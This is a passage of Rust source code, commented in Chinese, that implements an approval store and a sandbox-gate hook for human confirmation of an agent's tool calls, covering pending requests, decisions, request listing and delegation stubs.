    /// 会话视图的 call 键回填（终审 F1）：与上方 decide 同款单锁原子形态——
    /// by_call 索引寻址 + 跨会话拒绝收在同一把锁内。写成功时经双视图联动桥
    /// 镜像 adk 视图（同锁窗口，见 mirror_to_adk_view）。
    async fn decide_by_call(
        &self,
        function_call_id: &str,
        decision: ApprovalDecision,
    ) -> AppResult<bool> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        let key = (self.inner.tenant_id, function_call_id.to_string());
        let req_id = t.by_call.get(&key).copied();
        let hit = req_id
            .and_then(|id| t.waiting.get_mut(&id))
            .filter(|s| s.decided.is_none() && s.req.session_id == self.session_id)
            .map(|s| {
                s.decided = Some(decision.clone());
                true
            })
            .unwrap_or(false);
        if hit {
            mirror_to_adk_view(&mut t, function_call_id, &decision);
        }
        Ok(hit)
    }

    async fn pending_count(&self, tenant_id: Uuid) -> AppResult<u64> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.pending_count(tenant_id).await
    }

    async fn cancel_pending(&self, function_call_id: &str) -> AppResult<bool> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.cancel_pending(function_call_id).await
    }

    /// 会话视图归属查询：主实现三元组直接返回（session 维度一致性由视图自身
    /// decide 过滤兜底；此处不过滤 session，便于端点以 4101 语义统一判异）。
    async fn ownership(&self, request_id: Uuid) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.ownership(request_id).await
    }

    /// 会话视图归属查询的 call 键形态：主实现直接返回（口径同 ownership——
    /// 不过滤 session，端点以 4101 语义统一判异）。
    async fn ownership_by_call(
        &self,
        function_call_id: &str,
    ) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.ownership_by_call(function_call_id).await
    }
}

/// 宽接口 adk_core::ApprovalStore（governance.rs:1040，11 个必需方法 + 3 个默认方法）
/// 转发实现：pending/decide/take_decision 审批链路经同一 Tables 的 adk 侧视图（键形态
/// scope+fingerprint 与窄接口 request_id 不同型，无法无损互转——登记 deviations，双视图
/// 由联动桥 mirror_to_adk_view 条目定位桥接）；has_decision/record_pending_keyed 沿
/// trait 默认实现，take_approval override（返回完整 ToolApproval 含 message——默认
/// wrap take_decision 丢 message，镜像桥写入的 ask 文本/Deny reason 依赖 message
/// 到达 governed path，分叉预防）；delegation 三方法 V1 无操作（跨节点委托仲裁延后，
/// 登记 deviations）。装入 RunnerConfig.approval_store 由计划 3 agent 域接线。
#[async_trait::async_trait]
impl adk_core::ApprovalStore for ApprovalGateImpl {
    /// 登记等待决定：同 (scope, fingerprint) 重复登记保留原 requested_at。
    async fn record_pending(
        &self,
        scope: &adk_core::ApprovalScope,
        request: &adk_core::ToolConfirmationRequest,
    ) -> adk_core::Result<()> {
        let key = (scope.clone(), request.fingerprint());
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        t.adk_pending.entry(key).or_insert_with(|| AdkSlot {
            request: request.clone(),
            requested_at: chrono::Utc::now(),
        });
        Ok(())
    }

    /// 列 scope 内等待项，oldest first。
    async fn pending(
        &self,
        scope: &adk_core::ApprovalScope,
    ) -> adk_core::Result<Vec<adk_core::PendingApproval>> {
        let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        let mut rows: Vec<adk_core::PendingApproval> = t
            .adk_pending
            .iter()
            .filter(|((s, _), _)| s == scope)
            .map(|((_, fp), slot)| adk_core::PendingApproval {
                fingerprint: fp.clone(),
                request: slot.request.clone(),
                requested_at: slot.requested_at,
            })
            .collect();
        rows.sort_by_key(|p| p.requested_at);
        Ok(rows)
    }

    /// 记录决定并清除 pending 条目（trait 语义：decide 清 pending，has_decision 默认
    /// 实现据此工作）。
    async fn decide(
        &self,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
        approval: adk_core::ToolApproval,
    ) -> adk_core::Result<()> {
        let key = (scope.clone(), fingerprint.to_string());
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        t.adk_pending.remove(&key);
        t.adk_decisions.insert(key, approval);
        Ok(())
    }

    /// 取走 live 决定——完整 ToolApproval（含 message/edited_args）。本方法是
    /// take_approval override 的实现本体；take_decision 基于它回裸 decision。
    /// is_live 过滤原样保留（过期决定丢弃报 None）。镜像桥写入的 ask 答案文本 /
    /// Deny reason 经 message 到达 governed path（ToolApproval.message 语义 =
    /// "a response that stands in for the call's result"）。
    async fn take_approval(
        &self,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
    ) -> adk_core::Result<Option<adk_core::ToolApproval>> {
        let key = (scope.clone(), fingerprint.to_string());
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        let now = chrono::Utc::now();
        Ok(t.adk_decisions
            .remove(&key)
            .filter(|approval| approval.is_live(now)))
    }

    /// 取走 live 决定的裸形态（消费语义）；过期决定丢弃报 None。基于 take_approval
    /// 取完整条目后只回 decision（单源取回，不重复实现 is_live 过滤）。
    async fn take_decision(
        &self,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
    ) -> adk_core::Result<Option<adk_core::ToolConfirmationDecision>> {
        Ok(self
            .take_approval(scope, fingerprint)
            .await?
            .map(|approval| approval.decision))
    }

    /// ApprovalService 请求面：同 id 幂等创建，返回已存值。
    async fn create_request(
        &self,
        request: &adk_core::ApprovalRequest,
    ) -> adk_core::Result<adk_core::ApprovalRequest> {
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        Ok(t.requests
            .entry(request.id.clone())
            .or_insert_with(|| request.clone())
            .clone())
    }

    async fn get_request(&self, id: &str) -> adk_core::Result<Option<adk_core::ApprovalRequest>> {
        let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        Ok(t.requests.get(id).cloned())
    }

    /// CAS 替换：存储版本等于 expected_version 才替换；缺失/版本不符写 nothing 返回 false。
    async fn replace_request(
        &self,
        request: &adk_core::ApprovalRequest,
        expected_version: u64,
    ) -> adk_core::Result<bool> {
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        match t.requests.get(&request.id) {
            Some(stored) if stored.version == expected_version => {
                t.requests.insert(request.id.clone(), request.clone());
                Ok(true)
            }
            _ => Ok(false),
        }
    }

    /// 列举请求面：states/open_only/app/user/session 过滤，(created_at, id) 升序，
    /// after 游标，limit 截断。
    async fn list_requests(
        &self,
        query: &adk_core::ApprovalRequestQuery,
    ) -> adk_core::Result<Vec<adk_core::ApprovalRequest>> {
        let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        let mut rows: Vec<adk_core::ApprovalRequest> = t
            .requests
            .values()
            .filter(|r| {
                (query.states.is_empty() || query.states.contains(&r.state))
                    && (!query.open_only || r.is_open())
                    && query
                        .app_name
                        .as_ref()
                        .is_none_or(|a| *a == r.scope.app_name)
                    && query.user_id.as_ref().is_none_or(|u| *u == r.scope.user_id)
                    && query
                        .session_id
                        .as_ref()
                        .is_none_or(|s| *s == r.scope.session_id)
                    && query.after.as_ref().is_none_or(|c| c.precedes(r))
            })
            .cloned()
            .collect();
        rows.sort_by(|a, b| (&a.created_at, &a.id).cmp(&(&b.created_at, &b.id)));
        rows.truncate(query.limit);
        Ok(rows)
    }

    /// V1 无操作（登记 deviations：跨节点委托仲裁延后）。
    async fn put_delegation(
        &self,
        _delegation: &adk_core::ApprovalDelegation,
    ) -> adk_core::Result<()> {
        Ok(())
    }

    /// V1 返回空集。
    async fn delegations_to(
        &self,
        _to: &adk_core::principal::SubjectRef,
    ) -> adk_core::Result<Vec<adk_core::ApprovalDelegation>> {
        Ok(Vec::new())
    }

    /// V1 恒 false（无可删项）。
    async fn delete_delegation(&self, _id: &str) -> adk_core::Result<bool> {
        Ok(false)
    }
}

/// 沙箱调度接入点（接口反转，同 audit 模式）：默认编译（无注入时）恒 false——
/// 装配层（Task 13）以 `sandbox` feature 开启的实现经 [`set_sandbox_gate`] 替换，
/// 保持 approval 对 sandbox 的弱依赖。
mod sandbox_gate {
    use super::SANDBOX_GATE;

    pub fn can_sandbox(tool: &str, cmd: &str) -> bool {
        SANDBOX_GATE
            .get()
            .map(|g| g.can_sandbox(tool, cmd))
            .unwrap_or(false)
    }
}

/// 沙箱调度 gate 窄接口：白名单直判准入（实现方须完成复合命令先验与后端真沙箱
/// 判定——无 shell 元字符的单条命令 + 白名单命中 + wrap 产出 sandboxed=true 才可
/// 直判 Allow；Windows 占位 sandboxed=false 不得与白名单直放同时放开，ledger ⑥）。
pub trait SandboxGate: Send + Sync {
    fn can_sandbox(&self, tool: &str, cmd: &str) -> bool;
}

static SANDBOX_GATE: OnceLock<Arc<dyn SandboxGate>> = OnceLock::new();

/// 装配期注入（Task 13 server-core，feature "sandbox"）：进程级单例，重复装配幂等
/// 忽略（gate 无状态——同进程测试多次 serve 的合法场景；一次进程只该有一份判定面）。
pub fn set_sandbox_gate(gate: Arc<dyn SandboxGate>) -> AppResult<()> {
    SANDBOX_GATE.get_or_init(move || gate);
    Ok(())
}
